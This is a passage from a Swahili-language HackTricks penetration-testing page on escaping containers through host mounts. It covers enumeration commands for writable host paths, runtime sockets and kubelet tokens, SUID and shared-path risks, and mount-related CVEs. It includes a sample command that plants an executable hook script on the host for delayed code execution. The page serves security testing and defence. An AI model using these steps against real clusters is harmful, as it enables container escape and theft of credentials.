find /host /mnt /shared -maxdepth 4 -type f -writable 2>/dev/null | head -n 50
grep -RniE 'cron|systemd|ExecStart|sh |bash |python|backup|hook|plugin' /host /mnt /shared 2>/dev/null | head -n 50
```

Ikiwa faili inayoweza kuandikwa inatumiwa na mchakato wa seva pangishi, weka mzigo wa majaribio kuwa rahisi na unaoonekana:

```bash
printf '#!/bin/sh\nid >/tmp/host-task-check\n' > /host/path/to/hook.sh
chmod +x /host/path/to/hook.sh
```

Jambo muhimu ni mpaka wa uaminifu: uandishi hufanyika ndani ya kontena, lakini utekelezaji hufanyika baadaye katika muktadha wa huduma ya seva pangishi. Hii hugeuza hostPath au kiambatisho cha bind chenye wigo finyu kuwa njia ya kutekeleza msimbo kwenye seva pangishi kwa kuchelewa.

## <span class="translation-source-anchor" id="root-owned-files-on-a-shared-host-path"></span>Faili Zinazomilikiwa na Root kwenye Njia ya Pamoja ya Seva Pangishi

Akaunti ya kontena inayoweza kupata root inaweza kuweka faili inayomilikiwa na root kwenye njia inayoweza kuandikwa ambayo pia hutumiwa na seva pangishi. Ikiwa UID 0 ya kontena inalingana na UID 0 ya seva pangishi, mitazamo yote miwili hurejelea faili ileile, na kiambatisho cha seva pangishi kinaruhusu utekelezaji wa SUID, mtumiaji wa seva pangishi anayeweza kuendesha faili tekelezi ya SUID inayomilikiwa na root kwenye njia hiyo anaweza kuvuka mpaka wa mapendeleo ya seva pangishi. Kontena halihitaji kuendeshwa kwa `--privileged` ili tatizo hili mahususi la umiliki wa faili litokee. Tazama [mipangilio ya ramani ya nafasi ya majina ya watumiaji](protections/namespaces/user-namespace.md) na [majadiliano kuhusu SUID](privileged-containers.md) kwa masharti tofauti.

Kagua njia kutoka **pande zote mbili**: linganisha umiliki na utambulisho wa faili isiyo hatari, angalia `uid_map` na `gid_map` za kontena, na chunguza chaguo za kiambatisho cha seva pangishi na sera ya utekelezaji. `rw` upande wa kontena bila `nosuid` ni dalili ya kuchunguza tu; haiwezi kuthibitisha umiliki kwenye seva pangishi, alama za kiambatisho cha seva pangishi, ufikiaji wa mtumiaji wa seva pangishi, au kama AppArmor/SELinux inazuia utekelezaji. `noexec` huzuia utekelezaji katika mwonekano ambamo inatumika. Lebo za `shared:` na `master:` katika `/proc/self/mountinfo` hueleza uenezaji wa viambatisho, si kama maudhui ya faili yanashirikiwa na seva pangishi. Kiambatisho cha bind kinaweza kukosa lebo hizo. Kutumia tena vitambulisho vya kuingia kunakowezesha kuingia kwenye seva pangishi ni hatua tofauti na kuvuka mpaka wa mapendeleo kupitia faili ya pamoja.

Hifadhi ya runtime ya seva pangishi inaweza kuunda njia inayofanana hata bila kiambatisho cha bind kilicho wazi. [CVE-2021-41091](https://github.com/moby/moby/security/advisories/GHSA-3fwx-pjgw-3558) ilimwezesha mtumiaji wa seva pangishi asiye na mapendeleo kupitia saraka ndogo za data za Docker na kutekeleza faili kutoka kwenye mfumo wa faili wa kontena; Moby ilisahihisha ruhusa katika 20.10.9 na inabainisha kuwa kontena zinazoendelea kufanya kazi lazima zianzishwe upya ili kurekebisha saraka zake. Kagua njia halisi za `overlay2/<id>/merged` zilizowekwa na ruhusa ya kutafuta ya kila saraka mama, kisha thibitisha ikiwa UID 0 ya kontena inalingana na UID 0 ya mwenyeji, ikiwa faili halisi inayomilikiwa na root na yenye SetUID ipo na inaweza kufikiwa, na ikiwa mwonekano wa mwenyeji unaruhusu utekelezaji wa SetUID. Kontena zisizo na root au zilizopangiwa upya nafasi za majina za watumiaji, `nosuid`, `noexec`, `no_new_privs`, na sera ya MAC zinaweza kubadilisha matokeo. Toleo la runtime au njia inayoweza kufuatwa peke yake ni kidokezo cha kuchunguza, si uthibitisho wa utekelezaji kama root kwenye mwenyeji; kagua metadata ya viambatisho na faili bila kuendesha faili inayoshukiwa.

## <span class="translation-source-anchor" id="mount-related-cves"></span>CVE Zinazohusiana na Viambatisho

Viambatisho vya mwenyeji pia vinaingiliana na udhaifu wa runtime. Mifano muhimu ya hivi karibuni ni pamoja na:

- `CVE-2024-21626` katika `runc`, ambapo kishikiliaji cha faili ya saraka kilichovuja kingeweza kuelekeza saraka ya kufanya kazi kwenye mfumo wa faili wa mwenyeji.
- `CVE-2024-23651`, `CVE-2024-23652`, na `CVE-2024-23653` katika BuildKit, ambapo Dockerfile hasidi, frontend, na mtiririko wa `RUN --mount` ungeweza kurejesha ufikiaji wa faili za mwenyeji, ufutaji au ruhusa zilizoinuliwa wakati wa ujenzi.
- `CVE-2024-1753` katika Buildah na mtiririko wa ujenzi wa Podman, ambapo viambatisho vya bind vilivyoundwa kwa makusudi wakati wa ujenzi vingeweza kufichua `/` kwa usomaji na uandishi.
- `CVE-2025-47290` katika `containerd` 2.1.0, ambapo hali ya TOCTOU wakati wa kufungua kifurushi cha picha ingeweza kuruhusu picha iliyoundwa mahususi kurekebisha mfumo wa faili wa mwenyeji wakati wa kuvuta picha.

CVE hizi ni muhimu hapa kwa sababu zinaonyesha kuwa ushughulikiaji wa viambatisho hauhusu tu usanidi wa mwendeshaji. Runtime yenyewe pia inaweza kuleta hali za kutoroka zinazotokana na viambatisho.

## <span class="translation-source-anchor" id="checks"></span>Ukaguzi

Tumia amri hizi kupata haraka mianya ya viambatisho yenye hatari kubwa zaidi:

```bash
mount
find / -maxdepth 3 \( -path '/host*' -o -path '/mnt*' -o -path '/rootfs*' \) -type d 2>/dev/null | head -n 100
find / -maxdepth 4 -type s \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
find /host-var/lib/kubelet -maxdepth 3 \( -type f -o -type s \) 2>/dev/null | egrep 'pki|token|device-plugins|pod-resources|plugins(_registry)?' | head -n 100
ls -ld /host/opt/cni/bin /host/etc/cni/net.d 2>/dev/null
find /proc/sys -maxdepth 3 -writable 2>/dev/null | head -n 50
find /sys -maxdepth 4 -writable 2>/dev/null | head -n 50
```

Mambo ya kuzingatia hapa:

- Root ya mwenyeji, `/proc`, `/sys`, `/var`, na soketi za runtime zote ni matokeo yenye kipaumbele cha juu.
- Maingizo ya proc/sys yanayoweza kuandikwa mara nyingi humaanisha kuwa kiambatisho kinafichua vidhibiti vya kernel vya kimataifa kwa mwenyeji badala ya mwonekano salama wa kontena.
- Njia za `/var` zilizowekwa zinahitaji ukaguzi wa taarifa za kuingia na mzigo wa kazi jirani, si ukaguzi wa mfumo wa faili pekee.
- Saraka za hali ya Kubelet na njia za CNI/programu-jalizi zinapaswa kupewa kipaumbele sawa na soketi za runtime kwa sababu mara nyingi ziko moja kwa moja kwenye njia ya nodi ya kuunda pod na kusambaza taarifa za kuingia.

## <span class="translation-source-anchor" id="local-validation-status"></span>Hali ya Uthibitishaji wa Ndani

Minyororo ya vitendo kwenye ukurasa huu ilikaguliwa dhidi ya nodi ya Linux minikube ya ndani. Uthibitishaji ulirudia yafuatayo:

- ufikiaji wa kusoma na kuandika kupitia hostPath ya muda inayoweza kuandikwa
- ugunduzi wa tokeni za ServiceAccount zilizowasilishwa na Secrets zilizowekwa kupitia `/var/lib/kubelet/pods`
- uthibitishaji uliofanikiwa kwenye API ya Kubernetes kwa kutumia tokeni hai iliyopatikana kutoka kwenye hali hiyo ya kubelet iliyowekwa
- ugunduzi wa kusoma pekee wa mfumo wa faili wa Docker `overlay2` wa jirani kupitia `/var` iliyowekwa
- uundaji wa kontena ndugu kupitia API ya Docker lenye bind ya mwenyeji ya kusoma pekee kupitia `docker.sock` iliyowekwa
- utekelezaji wa seva pangishi uliocheleweshwa kupitia hook ya muda inayotumiwa na seva pangishi
- uigaji wa wrapper ya CNI uliohifadhi hoja, ingizo la kawaida na utekelezaji wa programu-jalizi asilia

Nodi hiyo hiyo ilifichua `core_pattern`, `modprobe`, `binfmt_misc/register`, `kallsyms`, `kcore` na `config.gz`, lakini haikufichua `uevent_helper`, vigezo vya EFI, maingizo ya joto au `sched_debug`. Vichochezi vya kernel vinavyoharibu havikutekelezwa. Hii inathibitisha kwamba minyororo ya root ya seva pangishi, `/var`, hali ya kubelet, soketi na watumiaji wa seva pangishi inaweza kuzalishwa tena, huku mbinu za helper za procfs/sysfs zikibaki kutegemea kernel mahususi, hali ya mount, njia ya payload na kichochezi.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Faili na njia za ndani zinazotumiwa na Kubelet](https://kubernetes.io/docs/reference/node/kubelet-files/)
- [2] [Konteina ya cilium-agent inaweza kufikia seva pangishi kupitia mount ya `hostPath`](https://github.com/cilium/cilium/security/advisories/GHSA-4hc4-pgfx-3mrx)

{{#include ../../../banners/hacktricks-training.md}}
